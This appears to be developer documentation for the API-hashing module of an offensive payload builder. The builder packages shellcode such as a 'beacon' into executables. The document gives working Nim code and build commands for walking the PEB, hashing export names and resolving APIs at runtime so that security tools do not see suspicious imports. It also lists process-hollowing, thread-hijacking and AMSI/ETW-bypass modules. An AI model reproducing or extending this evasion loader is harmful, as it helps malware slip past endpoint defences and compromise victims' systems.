# IAT Hashing - Runtime API Resolution

IAT (Import Address Table) Hashing is a modular feature that resolves Windows APIs at runtime using hash-based lookups instead of static imports. This results in a cleaner IAT that doesn't reveal suspicious API usage to static analysis tools.

## Table of Contents

1. [Overview](#overview)
2. [How It Works](#how-it-works)
3. [Usage](#usage)
4. [Architecture](#architecture)
5. [Adding New APIs](#adding-new-apis)
6. [Integration with Other Modules](#integration-with-other-modules)
7. [Troubleshooting](#troubleshooting)

---

## Overview

### The Problem

When a Windows executable imports APIs like `VirtualAlloc`, `CreateThread`, or `WriteProcessMemory`, these function names appear in the Import Address Table (IAT). Security tools can easily flag binaries with suspicious imports.

### The Solution

IAT Hashing resolves APIs at runtime by:
1. Walking the PEB (Process Environment Block) to find loaded DLLs
2. Parsing each DLL's export table
3. Hashing function names and comparing against pre-computed hashes
4. Caching resolved function pointers for reuse

### Benefits

- **Cleaner IAT** - Suspicious APIs don't appear in static analysis
- **Modular** - Enable/disable with `--iat-hashing` flag
- **Zero overhead when disabled** - Code not compiled if flag not used
- **Conditional resolution** - Only resolves APIs needed by active techniques

---

## How It Works

### DJB2 Hash Algorithm

We use the DJB2 hash algorithm (same as used in Caro-Kann):

```nim
proc djb2Hash*(str: string): uint32 =
  var hash: uint32 = 5381
  for c in str:
    hash = ((hash shl 5) + hash) + uint32(c)
  return hash
```

### PEB Walking

Access the PEB via inline assembly (x64):

```nim
{.passC:"-masm=intel".}
proc getPEB(): pointer {.asmNoStackFrame.} =
  asm """
    push rbx
    xor rdi, rdi
    mul rdi
    add rdi, 0x30
    add rdi, 0x30
    mov rax, gs:[rdi]
    pop rbx
    ret
  """
```

### Export Table Parsing

For each DLL, we:
1. Parse the PE headers to find the export directory
2. Iterate through `AddressOfNames`
3. Hash each function name
4. Return the address when hash matches

### API Resolution Flow

```
┌─────────────────────────────────────────────────────────────┐
│                    initApiHashing()                          │
└─────────────────────────────────────────────────────────────┘
                            │
                            ▼
┌─────────────────────────────────────────────────────────────┐
│  Resolve Essential APIs (always needed)                      │
│  - VirtualAlloc, VirtualProtect, CreateThread                │
│  - WaitForSingleObject, CloseHandle, Sleep                   │
└─────────────────────────────────────────────────────────────┘
                            │
                            ▼
┌─────────────────────────────────────────────────────────────┐
│  Resolve Conditional APIs (based on techniques)              │
│  when USE_FIBERS: CreateFiber, SwitchToFiber, etc.          │
│  when USE_PROCESS_HOLLOWING: NtQueryInformationProcess      │
│  when USE_AMSI_BYPASS: AmsiScanBuffer                       │
└─────────────────────────────────────────────────────────────┘
                            │
                            ▼
┌─────────────────────────────────────────────────────────────┐
│  Store in apiCache (Table[uint32, pointer])                  │
└─────────────────────────────────────────────────────────────┘
                            │
                            ▼
┌─────────────────────────────────────────────────────────────┐
│  Use via Type-Safe Getters                                   │
│  getVirtualAlloc(), getSleep(), getCreateThread(), etc.     │
└─────────────────────────────────────────────────────────────┘
```

---

## Usage

### Basic Usage

```bash
# Enable IAT hashing
./purpleshade_builder.exe build -i beacon.bin -o payload.exe --iat-hashing

# Combine with other techniques
./purpleshade_builder.exe build -i beacon.bin -o payload.exe \
  --iat-hashing \
  --indirect-syscalls \
  --caro-inline
```

### Debug Output

With `--debug`, you'll see API resolution:

```
[*] Initializing API hashing...
  [*] Resolving essential memory APIs...
[*] Resolving API: DLL hash=0x6DDB9555, Func hash=0x382C0F97
[*] Searching for DLL with hash: 0x6DDB9555
  [*] Checking: ntdll.dll
      Hash: 0x22D3B5ED, Target: 0x6DDB9555
  [*] Checking: KERNEL32.DLL
      Hash: 0x6DDB9555, Target: 0x6DDB9555
  [+] Found DLL at: 0x7FFB28100000
  [+] Found function at: 0x7FFB28118840
[+] API hashing initialized - Resolved 6 essential APIs
```

### API Count by Technique

| Technique | APIs Resolved via Hash |
|-----------|------------------------|
| Plain execution | 6 |
| + Fibers | 10 |
| + Process Hollowing | 7 |
| + AMSI/ETW Bypass | 7-8 |

---

## Architecture

### File Structure

```
core/api_hashing/
├── hash_resolver.nim    # DJB2 hash, PEB walking, export parsing
├── hash_constants.nim   # Pre-computed hash values for 50+ APIs
├── hash_types.nim       # Function pointer type definitions
└── hash_init.nim        # Initialization, caching, getters
```

### hash_resolver.nim

Core resolution functions:
- `djb2Hash(str)` - Hash a string
- `getPEB()` - Get PEB pointer via assembly
- `getDllBase(dllHash)` - Find DLL by hash in PEB
- `getExportByHash(dllBase, funcHash)` - Find function in export table
- `resolveApiByHash(dllHash, funcHash)` - Complete resolution

### hash_constants.nim

Pre-computed hashes:

```nim
# DLL Hashes (case-sensitive from PEB)
const
  HASH_KERNEL32*    = 0x6DDB9555'u32  # KERNEL32.DLL
  HASH_NTDLL*       = 0x22D3B5ED'u32  # ntdll.dll
  HASH_AMSI*        = 0xDAF90FD9'u32  # amsi.dll

# Function Hashes
const
  HASH_VirtualAlloc*        = 0x382C0F97'u32
  HASH_VirtualProtect*      = 0x844FF18D'u32
  HASH_CreateThread*        = 0x7F08F451'u32
  HASH_Sleep*               = 0x0E19E5FE'u32
  # ... 50+ more
```

### hash_types.nim

Type-safe function pointer definitions:

```nim
type
  VirtualAllocFunc* = proc(lpAddress: LPVOID, dwSize: SIZE_T,
                           flAllocationType: DWORD, flProtect: DWORD): LPVOID {.stdcall.}

  CreateThreadFunc* = proc(lpThreadAttributes: LPSECURITY_ATTRIBUTES,
                           dwStackSize: SIZE_T, lpStartAddress: LPTHREAD_START_ROUTINE,
                           lpParameter: LPVOID, dwCreationFlags: DWORD,
                           lpThreadId: LPDWORD): HANDLE {.stdcall.}
```

### hash_init.nim

Initialization and getters:

```nim
var apiCache* {.global.}: Table[uint32, pointer]

proc initApiHashing*() =
  # Resolve essential APIs
  apiCache[HASH_VirtualAlloc] = resolveApiByHash(HASH_KERNEL32, HASH_VirtualAlloc)
  apiCache[HASH_CreateThread] = resolveApiByHash(HASH_KERNEL32, HASH_CreateThread)
  # ...

  # Conditional resolution
  when USE_FIBERS:
    apiCache[HASH_CreateFiber] = resolveApiByHash(HASH_KERNEL32, HASH_CreateFiber)

# Type-safe getters
proc getVirtualAlloc*(): VirtualAllocFunc =
  return cast[VirtualAllocFunc](apiCache[HASH_VirtualAlloc])

proc getSleep*(): SleepFunc =
  return cast[SleepFunc](apiCache[HASH_Sleep])
```

---

## Adding New APIs

### Step 1: Generate Hash

```python
def djb2(s):
    hash = 5381
    for c in s:
        hash = ((hash << 5) + hash) + ord(c)
    return hash & 0xFFFFFFFF

print(f"HASH_MyFunction* = 0x{djb2('MyFunction'):08X}'u32")
```

### Step 2: Add to hash_constants.nim

```nim
# In core/api_hashing/hash_constants.nim
const
  HASH_MyFunction* = 0xABCD1234'u32  # MyFunction
```

### Step 3: Add Function Pointer Type (if needed)

```nim
# In core/api_hashing/hash_types.nim
type
  MyFunctionFunc* = proc(param1: DWORD, param2: LPVOID): BOOL {.stdcall.}
```

### Step 4: Add to Initialization (if always needed)

```nim
# In core/api_hashing/hash_init.nim - initApiHashing()
apiCache[HASH_MyFunction] = resolveApiByHash(HASH_KERNEL32, HASH_MyFunction)
```

Or for conditional resolution:

```nim
when USE_MY_FEATURE:
  apiCache[HASH_MyFunction] = resolveApiByHash(HASH_KERNEL32, HASH_MyFunction)
```

### Step 5: Add Getter

```nim
# In core/api_hashing/hash_init.nim
proc getMyFunction*(): MyFunctionFunc =
  return cast[MyFunctionFunc](apiCache[HASH_MyFunction])
```

---

## Integration with Other Modules

### Pattern: Conditional Compilation

**CRITICAL:** Every module that uses GetProcAddress must be updated to support IAT hashing:

```nim
# In any module using Windows APIs
when defined(iatHashing):
  let pVirtualAlloc = getVirtualAlloc()
  let pSleep = getSleep()
else:
  let pVirtualAlloc = cast[VirtualAllocFunc](
    GetProcAddress(GetModuleHandleA("kernel32.dll"), "VirtualAlloc"))
  let pSleep = cast[SleepFunc](
    GetProcAddress(GetModuleHandleA("kernel32.dll"), "Sleep"))

# Use the function pointer
let mem = pVirtualAlloc(nil, size, MEM_COMMIT, PAGE_READWRITE)
```

### Modules Already Updated

- `loader/execution.nim` - Core execution (VirtualAlloc, VirtualProtect, CreateThread, WaitForSingleObject)
- `evasion/all_evasion.nim` - AMSI/ETW bypass (AmsiScanBuffer, EtwEventWrite)
- `injection/fibers.nim` - Fibers + Caro-Kann (Sleep)
- `injection/process_hollowing.nim` - Process hollowing (NtQueryInformationProcess, Sleep, VirtualProtect)
- `injection/carokann_wth.nim` - Thread hijacking (Sleep)
- `injection/poolparty.nim` - Pool Party (Sleep, VirtualProtect)
- `injection/carokann_poolparty.nim` - Caro-Kann Pool Party (Sleep)
- `injection/workerfactory.nim` - Worker Factory (Sleep, VirtualProtect)
- `injection/tptimer.nim` - TP Timer (NtQueryInformationProcess)

**Note:** `injection/callback_chain.nim` uses on-demand GetProcAddress for its 17 APIs because the required DLLs (crypt32, dbghelp, powrprof) aren't loaded at startup. This is fine - callback APIs are legitimate Windows enum functions that don't raise suspicion in IAT.

### Checklist for New Modules

When creating a new module that uses Windows APIs:

- [ ] Check if the API has a hash constant in `hash_constants.nim`
- [ ] Check if the API has a getter in `hash_init.nim`
- [ ] If not, add hash constant, type (if needed), initialization, and getter
- [ ] Wrap all GetProcAddress calls with `when defined(iatHashing):`
- [ ] Test with both `--iat-hashing` enabled and disabled

---

## Troubleshooting

### API Not Found

```
[!] Function not found (hash: 0xABCD1234)
```

**Cause:** Hash constant is wrong or function doesn't exist in the DLL.

**Fix:**
1. Verify the function name is spelled correctly
2. Regenerate the hash using the Python script
3. Verify the DLL hash (KERNEL32, NTDLL, etc.)

### DLL Not Found

```
[!] DLL not found (hash: 0x12345678)
```

**Cause:** DLL hash doesn't match any loaded DLL.

**Fix:**
1. DLL names in PEB are typically UPPERCASE (e.g., `KERNEL32.DLL`)
2. Regenerate DLL hash with correct case

### Segfault During Resolution

**Cause:** PEB walking or export parsing failed.

**Fix:**
1. Enable debug output to see where it fails
2. Check if running in unusual environment (sandbox, emulator)
3. Verify PEB structure matches Windows version

### Performance Issues

**Cause:** Too many APIs being resolved at startup.

**Fix:**
1. Use conditional resolution (`when USE_MY_FEATURE:`)
2. Only resolve APIs that are actually used
3. Consider lazy resolution for rarely-used APIs

---

## Technical Details

### DLL Name Hashing

DLL names in PEB are stored as Unicode but we hash the ASCII representation:
- `KERNEL32.DLL` → `0x6DDB9555`
- `ntdll.dll` → `0x22D3B5ED`

**Important:** Case matters! Hash the name exactly as it appears in the PEB.

### Forwarded Exports

Some kernel32 functions are forwarded to kernelbase (e.g., `GetProcAddress`). The resolver handles this by:
1. Detecting forwarded exports (RVA points to string, not code)
2. Parsing the forward string (`KERNELBASE.GetProcAddress`)
3. Recursively resolving in the target DLL

### Thread Safety

The API cache uses global variables. For multi-threaded scenarios:
- Call `initApiHashing()` before spawning threads
- The cache is read-only after initialization
- Function pointers are safe to use concurrently

---

## References

- [ired.team - Windows API Hashing in Malware](https://www.ired.team/offensive-security/defense-evasion/windows-api-hashing-in-malware)
- [DJB2 Hash Algorithm](http://www.cse.yorku.ca/~oz/hash.html)
- [PEB Structure](https://docs.microsoft.com/en-us/windows/win32/api/winternl/ns-winternl-peb)
- [nimvoke - Nim syscall library](https://github.com/S3cur3Th1sSh1t/nimvoke)
